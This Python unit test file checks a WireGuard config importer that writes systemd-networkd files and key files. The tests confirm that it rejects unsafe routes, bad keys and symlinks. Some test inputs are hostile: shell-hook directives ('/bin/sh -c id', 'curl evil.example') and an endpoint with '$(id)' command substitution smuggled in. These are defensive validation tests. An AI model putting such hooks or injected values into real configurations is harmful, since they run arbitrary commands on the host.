import base64
import os
import stat
import tempfile
import unittest

import import_wireguard as wg


def _b64_key(byte_val: int) -> str:
    return base64.b64encode(bytes([byte_val]) * 32).decode("ascii")


class ImportWireGuardTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.net_dir = os.path.join(self.tmp.name, "network")
        self.key_dir = os.path.join(self.tmp.name, "wg-keys")
        self.conf_path = os.path.join(self.tmp.name, "wg-mesh.conf")

    def tearDown(self):
        self.tmp.cleanup()

    def _write_conf(self, content: str) -> None:
        with open(self.conf_path, "w", encoding="utf-8") as fh:
            fh.write(content)

    def test_valid_multi_peer_config_writes_netdev_network_and_keyfiles(self):
        priv = _b64_key(0x11)
        peer1_pub = _b64_key(0x22)
        peer1_psk = _b64_key(0x33)
        peer2_pub = _b64_key(0x44)

        self._write_conf(
            f"""
            [Interface]
            PrivateKey = {priv}
            Address = 100.127.250.2/24
            ListenPort = 51820

            [Peer]
            # main server
            PublicKey = {peer1_pub}
            PresharedKey = {peer1_psk}
            AllowedIPs = 100.127.250.1/32
            Endpoint = 95.173.206.45:51820
            PersistentKeepalive = 25

            [Peer]
            # staff monarch unseal
            PublicKey = {peer2_pub}
            AllowedIPs = 100.127.250.10/32
            PersistentKeepalive = 0
            """
        )

        self.assertTrue(wg.import_wireguard_config(self.conf_path, self.net_dir, self.key_dir))

        netdev_path = os.path.join(self.net_dir, "20-elektrine-wg-mesh.netdev")
        network_path = os.path.join(self.net_dir, "20-elektrine-wg-mesh.network")
        key_path = os.path.join(self.key_dir, "wg-mesh.key")
        psk_path = os.path.join(self.key_dir, "wg-mesh-peer-01.psk")

        with open(netdev_path, "r", encoding="utf-8") as fh:
            netdev = fh.read()
        with open(network_path, "r", encoding="utf-8") as fh:
            network = fh.read()
        with open(key_path, "r", encoding="utf-8") as fh:
            key_text = fh.read().strip()
        with open(psk_path, "r", encoding="utf-8") as fh:
            psk_text = fh.read().strip()

        self.assertEqual(key_text, priv)
        self.assertEqual(psk_text, peer1_psk)
        self.assertNotIn(priv, netdev)
        self.assertNotIn(peer1_psk, netdev)
        self.assertIn(f"PrivateKeyFile={key_path}", netdev)
        self.assertIn(f"PresharedKeyFile={psk_path}", netdev)
        self.assertIn("ListenPort=51820", netdev)
        self.assertIn("AllowedIPs=100.127.250.1/32", netdev)
        self.assertIn("AllowedIPs=100.127.250.10/32", netdev)
        self.assertIn("Endpoint=95.173.206.45:51820", netdev)

        self.assertIn("Name=wg-mesh", network)
        self.assertIn("RequiredForOnline=no", network)
        self.assertIn("ConfigureWithoutCarrier=yes", network)
        self.assertIn("Address=100.127.250.2/24", network)

        self.assertEqual(stat.S_IMODE(os.stat(netdev_path).st_mode) & 0o177, 0o040 & 0o177)
        self.assertEqual(stat.S_IMODE(os.stat(key_path).st_mode) & 0o137, 0)

    def test_rejects_default_route_and_non_cgnat_cidrs(self):
        priv = _b64_key(0x11)
        pub = _b64_key(0x22)
        for bad_allowed in ("0.0.0.0/0", "::/0", "10.0.0.1/32", "192.168.1.5/32", "1.1.1.1/32"):
            self._write_conf(
                f"""
                [Interface]
                PrivateKey = {priv}
                Address = 100.127.250.2/24
                [Peer]
                PublicKey = {pub}
                AllowedIPs = {bad_allowed}
                """
            )
            with self.assertRaises(wg.WireGuardConfigError, msg=bad_allowed):
                wg.import_wireguard_config(self.conf_path, self.net_dir, self.key_dir)

        self._write_conf(
            f"""
            [Interface]
            PrivateKey = {priv}
            Address = 10.10.0.2/24
            [Peer]
            PublicKey = {pub}
            AllowedIPs = 100.127.250.1/32
            """
        )
        with self.assertRaises(wg.WireGuardConfigError):
            wg.import_wireguard_config(self.conf_path, self.net_dir, self.key_dir)

    def test_rejects_shell_hooks_bad_keys_bad_endpoint_and_symlinks(self):
        priv = _b64_key(0x11)
        pub = _b64_key(0x22)

        for directive in ("PostUp = /bin/sh -c id", "PreUp = curl evil.example", "Table = 1234"):
            self._write_conf(
                f"""
                [Interface]
                PrivateKey = {priv}
                Address = 100.127.250.2/24
                {directive}
                [Peer]
                PublicKey = {pub}
                AllowedIPs = 100.127.250.1/32
                """
            )
            with self.assertRaises(wg.WireGuardConfigError, msg=directive):
                wg.import_wireguard_config(self.conf_path, self.net_dir, self.key_dir)

        self._write_conf(
            f"""
            [Interface]
            PrivateKey = not-a-valid-key
            Address = 100.127.250.2/24
            [Peer]
            PublicKey = {pub}
            AllowedIPs = 100.127.250.1/32
            """
        )
        with self.assertRaises(wg.WireGuardConfigError):
            wg.import_wireguard_config(self.conf_path, self.net_dir, self.key_dir)

        self._write_conf(
            f"""
            [Interface]
            PrivateKey = {priv}
            Address = 100.127.250.2/24
            [Peer]
            PublicKey = {pub}
            AllowedIPs = 100.127.250.1/32
            Endpoint = evil.example$(id):51820
            """
        )
        with self.assertRaises(wg.WireGuardConfigError):
            wg.import_wireguard_config(self.conf_path, self.net_dir, self.key_dir)

        real_conf = os.path.join(self.tmp.name, "real.conf")
        link_conf = os.path.join(self.tmp.name, "link.conf")
        with open(real_conf, "w", encoding="utf-8") as fh:
            fh.write("[Interface]\n")
        os.symlink(real_conf, link_conf)
        with self.assertRaises(wg.WireGuardConfigError):
            wg.import_wireguard_config(link_conf, self.net_dir, self.key_dir)

    def test_missing_file_returns_false(self):
        self.assertFalse(wg.import_wireguard_config(self.conf_path, self.net_dir, self.key_dir))


if __name__ == "__main__":
    unittest.main()
